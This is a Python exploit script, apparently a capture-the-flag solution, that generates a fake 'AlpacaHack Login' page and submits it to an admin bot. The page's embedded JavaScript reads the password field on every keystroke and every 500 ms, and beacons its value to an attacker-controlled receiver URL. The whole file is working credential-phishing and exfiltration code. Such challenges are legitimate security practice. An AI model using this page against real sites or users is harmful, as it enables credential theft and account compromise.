#!/usr/bin/env python3
# usage: looks-like-alpacahack.py WEB_URL BOT_URL RECEIVER_URL [PAGE_URL]
# Admin bot visits PAGE_URL (default RECEIVER_URL, must serve PAGE_HTML as text/html,
# e.g. RequestBin response body). Page leaks the typed password via beacons to RECEIVER_URL.
import sys, json, urllib.request

PAGE_HTML = """<!DOCTYPE html><html><head><title>AlpacaHack Login</title></head><body>
<form><input name="email"><input name="password" type="password"></form>
<script>
var R="__RECV__",p=document.querySelector("input[name=password]");
function s(){(new Image()).src=R+(R.indexOf("?")<0?"?":"&")+"f="+encodeURIComponent(p.value)+"&t="+Date.now();}
p.addEventListener("input",s);
setInterval(s,500);
</script></body></html>"""

def main():
    web, bot, recv = sys.argv[1:4]
    page = sys.argv[4] if len(sys.argv) > 4 else recv
    print(PAGE_HTML.replace("__RECV__", recv))  # host this at PAGE_URL
    req = urllib.request.Request(bot.rstrip("/") + "/api/report",
        data=json.dumps({"url": page}).encode(), headers={"Content-Type": "application/json"})
    print(urllib.request.urlopen(req, timeout=30).read().decode(), file=sys.stderr)
    print("flag appears in receiver query param f= (take the longest)", file=sys.stderr)
main()
